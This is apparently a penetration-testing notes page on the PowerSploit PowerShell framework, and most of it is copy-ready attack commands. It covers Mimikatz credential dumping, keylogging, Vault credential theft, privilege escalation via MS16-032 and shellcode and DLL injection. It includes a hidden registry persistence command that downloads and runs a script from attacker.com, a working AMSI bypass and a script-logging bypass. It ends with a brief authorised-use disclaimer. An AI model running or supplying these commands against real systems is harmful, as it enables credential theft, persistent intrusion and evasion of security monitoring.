# PowerSploit Module

> **Premier PowerShell Exploitation Framework for Penetration Testing**

## 🎯 Overview

PowerSploit is a comprehensive collection of Microsoft PowerShell modules designed for penetration testing and post-exploitation activities. It provides offensive security professionals with a powerful toolkit that leverages PowerShell's native capabilities for **[[Living Off the Land]]** attacks.

## 📦 Installation and Setup

### Download PowerSploit
```powershell
# Download from GitHub
$url = "https://github.com/PowerShellMafia/PowerSploit/archive/master.zip"
$output = "C:\Tools\PowerSploit-master.zip"
Invoke-WebRequest -Uri $url -OutFile $output

# Extract archive
Expand-Archive -Path $output -DestinationPath "C:\Tools\"
```

### Module Installation
```powershell
# Find PowerShell module path
$Env:PSModulePath

# Copy to user module directory
$moduleDir = "$env:USERPROFILE\Documents\WindowsPowerShell\Modules\PowerSploit"
Copy-Item -Recurse -Path "C:\Tools\PowerSploit-master\*" -Destination $moduleDir
```

### Import PowerSploit
```powershell
# Import all PowerSploit modules
Import-Module PowerSploit

# Verify import
Get-Module PowerSploit

# List available cmdlets
Get-Command -Module PowerSploit
```

## 🔧 PowerSploit Modules

### 1. **Antimalware**
Tools for testing antimalware and EDR solutions:
- `Find-AVSignature` - Identify AV signatures
- `Invoke-WindowsDefenderBypass` - Bypass Windows Defender

### 2. **CodeExecution**
Execute code in various ways:
- `Invoke-DllInjection` - Inject DLL into processes
- `Invoke-ReflectivePEInjection` - Reflective PE loading
- `Invoke-Shellcode` - Execute shellcode in memory
- `Invoke-WmiCommand` - Execute commands via WMI

### 3. **Exfiltration**
Data extraction and exfiltration:
- `Invoke-Mimikatz` - Extract credentials from memory
- `Get-Keystrokes` - Capture keystrokes
- `Get-TimedScreenshot` - Capture screenshots
- `Get-VaultCredential` - Extract Windows Vault credentials

### 4. **Mayhem**
System disruption and denial of service:
- `Set-MasterBootRecord` - Modify boot records
- `Set-CriticalProcess` - Make process critical

### 5. **Persistence**
Maintain access to compromised systems:
- `Add-Persistence` - Create persistent access
- `Install-SSP` - Install Security Support Provider
- `Get-SecurityPackages` - Enumerate security packages

### 6. **Privesc**
Privilege escalation techniques:
- `Get-System` - Escalate to SYSTEM privileges
- `Invoke-MS16032` - MS16-032 privilege escalation
- `Get-ProcessTokenPrivilege` - Token privilege manipulation

### 7. **Reconnaissance**
Information gathering and enumeration:
- `Get-NetDomain` - Domain enumeration
- `Get-NetUser` - User enumeration
- `Get-NetGroup` - Group enumeration
- `Get-NetComputer` - Computer enumeration
- `Invoke-ShareFinder` - Find network shares

### 8. **ScriptModification**
Modify and obfuscate scripts:
- `Out-EncodedCommand` - Encode PowerShell commands
- `Out-CompressedDll` - Compress and encode DLLs

## 🚀 Common PowerSploit Usage

### System Information Gathering
```powershell
# Domain enumeration
Get-NetDomain
Get-NetDomainController

# User enumeration
Get-NetUser -AdminCount
Get-NetUser -SPN

# Computer enumeration
Get-NetComputer -OperatingSystem "*Server*"
Get-NetComputer -Ping
```

### Credential Harvesting
```powershell
# Extract credentials from memory
Invoke-Mimikatz -Command '"sekurlsa::logonpasswords"'

# Extract from Windows Vault
Get-VaultCredential

# Capture keystrokes
Get-Keystrokes -LogPath C:\temp\keys.txt
```

### Network Reconnaissance
```powershell
# Find network shares
Invoke-ShareFinder -CheckShareAccess

# Find local admin access
Find-LocalAdminAccess

# Map domain trusts
Get-NetDomainTrust
Get-NetForestTrust
```

### Privilege Escalation
```powershell
# Get SYSTEM privileges
Get-System

# Check token privileges
Get-ProcessTokenPrivilege -Id $PID

# Exploit MS16-032
Invoke-MS16032 -Command "cmd.exe"
```

## 🎯 Advanced Techniques

### Memory-based Execution
```powershell
# Execute shellcode in memory
$shellcode = @(0xfc,0x48,0x83,0xe4,0xf0,0xe8...)
Invoke-Shellcode -Shellcode $shellcode

# Reflective DLL injection
Invoke-ReflectivePEInjection -PEPath C:\Tools\payload.dll -ProcId 1234
```

### Persistence Mechanisms
```powershell
# Registry persistence
Add-Persistence -Method Registry -Key HKCU -Value 'Updater' -PayloadPath C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -Arguments '-W Hidden -Command "IEX (New-Object Net.WebClient).DownloadString(''http://attacker.com/payload.ps1'')"'

# Scheduled task persistence
Add-Persistence -Method ScheduledTask -TaskName 'SystemUpdate' -PayloadPath powershell.exe -Arguments '-W Hidden -enc <base64_payload>'
```

### Evasion Techniques
```powershell
# Encode commands to avoid detection
$command = 'Get-Process'
Out-EncodedCommand -Command $command

# Script block logging bypass
$module = Get-Module PSReadline
$module.ModuleBase = ""
```

## 🛡️ Antivirus Considerations

### Detection Avoidance
```powershell
# Load PowerSploit in memory without disk writes
IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/Invoke-Portscan.ps1')

# Use reflection to load assemblies
[System.Reflection.Assembly]::Load([Convert]::FromBase64String($base64Assembly))
```

### AMSI Bypass
```powershell
# AMSI bypass technique
$a = 'System.Management.Automation.AmsiUtils'
$b = $a.GetType().GetField('amsiInitFailed','NonPublic,Static')
$b.SetValue($null,$true)
```

## 🔍 Practical Examples

### Domain Enumeration Script
```powershell
# Comprehensive domain reconnaissance
function Invoke-DomainEnum {
    Write-Host "[+] Starting domain enumeration..." -ForegroundColor Green
    
    # Domain information
    $domain = Get-NetDomain
    Write-Host "[*] Domain: $($domain.Name)"
    
    # Domain controllers
    $dcs = Get-NetDomainController
    Write-Host "[*] Domain Controllers: $($dcs.Count)"
    
    # Administrative users
    $admins = Get-NetUser -AdminCount
    Write-Host "[*] Administrative Users: $($admins.Count)"
    
    # Computers
    $computers = Get-NetComputer -Ping
    Write-Host "[*] Live Computers: $($computers.Count)"
    
    # Shares with access
    $shares = Invoke-ShareFinder -CheckShareAccess
    Write-Host "[*] Accessible Shares: $($shares.Count)"
}

Invoke-DomainEnum
```

### Automated Privilege Escalation
```powershell
# Multi-method privilege escalation
function Invoke-PrivescCheck {
    Write-Host "[+] Checking privilege escalation opportunities..." -ForegroundColor Green
    
    # Check current privileges
    $currentUser = [System.Security.Principal.WindowsIdentity]::GetCurrent()
    $principal = New-Object System.Security.Principal.WindowsPrincipal($currentUser)
    
    if (-not $principal.IsInRole([System.Security.Principal.WindowsBuiltInRole]::Administrator)) {
        Write-Host "[*] Current user is not admin, attempting escalation..."
        
        # Try Get-System
        try {
            Get-System
            Write-Host "[+] Successfully escalated to SYSTEM" -ForegroundColor Green
        } catch {
            Write-Host "[-] Get-System failed: $($_.Exception.Message)" -ForegroundColor Red
        }
        
        # Try MS16-032 if Get-System fails
        try {
            Invoke-MS16032 -Command "whoami"
            Write-Host "[+] MS16-032 exploit available" -ForegroundColor Green
        } catch {
            Write-Host "[-] MS16-032 failed: $($_.Exception.Message)" -ForegroundColor Red
        }
    } else {
        Write-Host "[+] Already running as administrator" -ForegroundColor Green
    }
}

Invoke-PrivescCheck
```

## 📚 Help and Documentation

### Getting Help
```powershell
# Get help for specific PowerSploit cmdlets
Get-Help Invoke-Mimikatz -Full
Get-Help Get-NetUser -Examples
Get-Help Add-Persistence -Detailed

# List all PowerSploit functions
Get-Command -Module PowerSploit | Sort-Object Name
```

### Module Information
```powershell
# Get module details
Get-Module PowerSploit | Format-List

# Check module manifest
Test-ModuleManifest "$env:USERPROFILE\Documents\WindowsPowerShell\Modules\PowerSploit\PowerSploit.psd1"
```

## 🔗 Related Topics

- **[[PowerShell Modules]]** - Understanding PowerShell module system
- **[[Invoke-Mimikatz]]** - Credential extraction techniques  
- **[[PowerShell Persistence]]** - Maintaining access methods
- **[[PowerShell Obfuscation]]** - Evading detection
- **[[Living Off the Land]]** - Using built-in tools

## ⚠️ Legal and Ethical Considerations

- **Only use PowerSploit in authorized penetration tests**
- **Obtain proper written authorization** before use
- **Follow responsible disclosure** for vulnerabilities found
- **Understand local laws** regarding penetration testing tools
- **Use in controlled environments** for education and testing

## 🏷️ Tags

#powersploit #powershell #pentest #exploitation #post-exploitation #mimikatz #privilege-escalation

---

**Previous**: [[PowerShell Modules]]  
**Next**: [[Invoke-Mimikatz]]
